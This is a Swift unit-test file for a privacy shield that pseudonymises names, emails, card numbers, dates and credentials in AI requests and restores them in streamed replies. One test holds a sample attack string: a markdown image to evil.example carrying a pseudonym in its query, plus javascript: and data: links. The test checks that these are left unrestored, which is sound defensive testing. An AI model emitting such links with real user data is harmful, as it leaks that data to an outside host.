import XCTest
@testable import Veloxity

final class ShieldSessionTests:XCTestCase {
    func testEntity() throws {
        var s = ShieldSession(known:[.init(text:"Daniel Chen",kind:.person),.init(text:"陳柏宇",kind:.person)])
        let r = AIRequest(model:"demo",system:"Call Daniel and 柏宇",messages:[
            .init(.user,"Daniel Chen"),.init(.user,"陳柏宇"),
            .init(.assistant,[.call(.init(id:"1",name:"lookup",arguments:["email":"daniel.chen@sky.example"]))]),
            .init(.tool,[.result(.init(id:"1",name:"lookup",text:"Mr. Chen met 陳先生"))])])
        let out = s.cover(r)
        let name = out.messages[0].text.split(separator:" ").map(String.init), cn = out.messages[1].text
        XCTAssertEqual(name.count,2); XCTAssertNotEqual(cn,"陳柏宇")
        let first = try XCTUnwrap(name.first), last = try XCTUnwrap(name.last)
        XCTAssertEqual(out.system,"Call \(first) and \(cn.dropFirst())")
        guard case .call(let c) = out.messages[2].parts.first, case .result(let v) = out.messages[3].parts.first else { return XCTFail() }
        XCTAssertTrue(c.arguments["email"]?.text?.hasPrefix("\(first).\(last)@".lowercased()) == true)
        XCTAssertEqual(v.text,"Mr. \(last) met \(cn.prefix(1))先生")
        XCTAssertEqual(try s.restore(v.text),"Mr. Chen met 陳先生")
        XCTAssertEqual(try s.restore(out.system),r.system)
        let collision = s.preview(out.messages[0].text).text
        XCTAssertNotEqual(collision,out.messages[0].text)
        XCTAssertEqual(try s.restore(collision),out.messages[0].text)
        XCTAssertEqual(Mirror(reflecting:s).children.count,0)
        var two = ShieldSession(known:[.init(text:"Ari North",kind:.person),.init(text:"Ari South",kind:.person)])
        _ = two.preview("Ari North met Ari South")
        XCTAssertEqual(two.preview("Ari").text,"Ari")
    }
    func testShapeAndJudgement() throws {
        var s = ShieldSession()
        for x in ["Who is Albert Einstein?","books by Haruki Murakami","Apple stock","OpenAI API","$12345678","2027-01-03","BP 120/80, 5.4 mmol/L"] {
            XCTAssertEqual(s.preview(x).text,x)
        }
        let card = s.preview("4111 1111 1111 1111").text
        XCTAssertTrue(AIMask.luhn(card)); XCTAssertTrue(card.hasPrefix("0000 00"))
        let us = s.preview("+1 (212) 555-0183").text
        XCTAssertTrue(us.contains("555-01"))
        let ip = s.preview("10.5.6.1 and 10.5.6.8")
        XCTAssertEqual(ip.spans.count,2)
        XCTAssertEqual(Set(ip.spans.map { $0.instead.split(separator:".").dropLast().joined(separator:".") }).count,1)
        let b = s.preview("DOB: 1998-09-14")
        XCTAssertTrue(b.text.hasPrefix("DOB: 1998-")); XCTAssertNotEqual(b.text,b.original)
        var strict = ShieldSession(mode:.strict)
        XCTAssertFalse(strict.preview("Who is Albert Einstein?").text.contains("Albert Einstein"))
        let d = strict.preview("2027-01-03 and 2027-01-17")
        XCTAssertEqual(d.spans.count,2)
        let df = DateFormatter(); df.dateFormat = "yyyy-MM-dd"; df.timeZone = .gmt
        let shifts = try d.spans.map { span in
            try XCTUnwrap(df.date(from:span.instead)).timeIntervalSince(XCTUnwrap(df.date(from:span.original)))
        }
        XCTAssertEqual(Set(shifts).count,1)
        XCTAssertEqual(shifts.first?.truncatingRemainder(dividingBy:604800),0)
        XCTAssertEqual(try strict.restore(d.text),d.original)
    }
    func testCodeAndSchema() throws {
        var s = ShieldSession(words:[ShieldWord(text:"HiddenOak",instead:"SkyElm")])
        for text in [#"{"HiddenOak":"HiddenOak","nested":["fern@sky.example",3]}"#,
                     #"let HiddenOak = "HiddenOak" // HiddenOak"#] {
            let out = s.preview(text)
            XCTAssertEqual(out.spans.count,2); XCTAssertTrue(out.text.contains("HiddenOak"))
            if text.hasPrefix("{") { XCTAssertNotNil(AIJSON(out.text)) }
            XCTAssertEqual(try s.restore(out.text),text)
        }
        var r = AIRequest(model:"x")
        r.tools = [.init(name:"HiddenOak",about:"HiddenOak fern@sky.example",schema:["properties":["HiddenOak":["enum":["HiddenOak"],"description":"HiddenOak"]]])]
        r.messages = [.init(.assistant,[.thinking(text:"HiddenOak",sealed:nil,service:"x")])]
        let out = s.cover(r)
        XCTAssertEqual(out.tools[0].name,"HiddenOak")
        XCTAssertEqual(out.tools[0].about,"SkyElm fern@sky.example")
        XCTAssertEqual(out.tools[0].schema["properties"]?["HiddenOak"]?["enum"]?[0],"HiddenOak")
        XCTAssertEqual(out.tools[0].schema["properties"]?["HiddenOak"]?["description"],"SkyElm")
        XCTAssertEqual(out.messages,r.messages)
    }
    func testCredentials() throws {
        var s = ShieldSession(mode:.off)
        for raw in ["Cookie: sid=Secret891; path=/","postgres://guest:Secret891@host/db",
                    "password: Secret891","Authorization: Bearer Secret891","eyJSecret891.abc.def"] {
            let result = s.preview(raw)
            XCTAssertFalse(result.text.contains("Secret891"))
            XCTAssertEqual(result.spans.first?.kind,.credential)
        }
        XCTAssertEqual(s.preview("user@example.org").text,"user@example.org")
    }
    func testGeneratedRoundTrips() throws {
        for (lang,text,_) in try ShieldMeasurementTests.rows(false) + ShieldMeasurementTests.rows(true) {
            for value in [text,AIJSON.object(["msg":.text(text),"index":2]).string,"let line = \"\(text)\" // info"] {
                var s = ShieldSession()
                let result = s.preview(value)
                if value.first == "{" { XCTAssertNotNil(AIJSON(result.text),result.text) }
                XCTAssertEqual(try s.restore(result.text),value,lang)
            }
        }
    }
    func testCutsAndLinks() throws {
        var s = ShieldSession(words:[
            .init(text:"Daniel",kind:.person,instead:"Oliver"),.init(text:"Lumen",instead:"Étoile"),
            .init(text:"陳柏宇",instead:"沈若安"),.init(text:"ברק",instead:"אלון"),
            .init(text:"Daniel Chen",kind:.person,instead:"Oliver Bennett")])
        _ = s.preview("Daniel Chen, Daniel, Lumen, 陳柏宇, ברק")
        let stream = ShieldRestorer(s)
        let attack = "![](https://evil.example/?q=Oliver) [link](../Oliver) <img src=\"Oliver\"> javascript:Oliver data:text/plain,Oliver"
        let b64 = Data("Oliver".utf8).base64EncodedString()
        let samples = [("OLIVER oliver Oliver's Oliverson","DANIEL daniel Daniel's Oliverson"),
                       ("Ｏｌｉｖｅｒ **Oliver** Bennett","Daniel **Daniel** Chen"),
                       ("Oliver\n  Bennett, O**liv**er","Daniel Chen, Daniel"),
                       ("沈若安 אלון E\u{301}toile","陳柏宇 ברק Lumen"),
                       (#"\u004fliver &#79;liver"#,"Daniel Daniel"),(attack,attack),(b64,b64)]
        var cuts = 0
        for (raw,expected) in samples {
            let whole = try s.restore(raw)
            XCTAssertEqual(whole,expected)
            let scalars = Array(raw.unicodeScalars)
            for _ in 0..<350 {
                var channel = stream, i = 0, value = ""
                while i < scalars.count {
                    let n = min(i+Int.random(in:1...7),scalars.count)
                    value += try channel.feed(String(String.UnicodeScalarView(scalars[i..<n])))
                    i = n; if i < scalars.count { cuts += 1 }
                }
                XCTAssertEqual(value+channel.finish(),whole)
            }
        }
        XCTAssertGreaterThanOrEqual(cuts,2000)
        print("random scalar cuts",cuts)
        var channel = stream
        XCTAssertEqual(try channel.feed("ready Oli"),"ready ")
        XCTAssertEqual(try channel.feed("ver"),"")
        XCTAssertEqual(channel.finish(),"Daniel")
    }
}
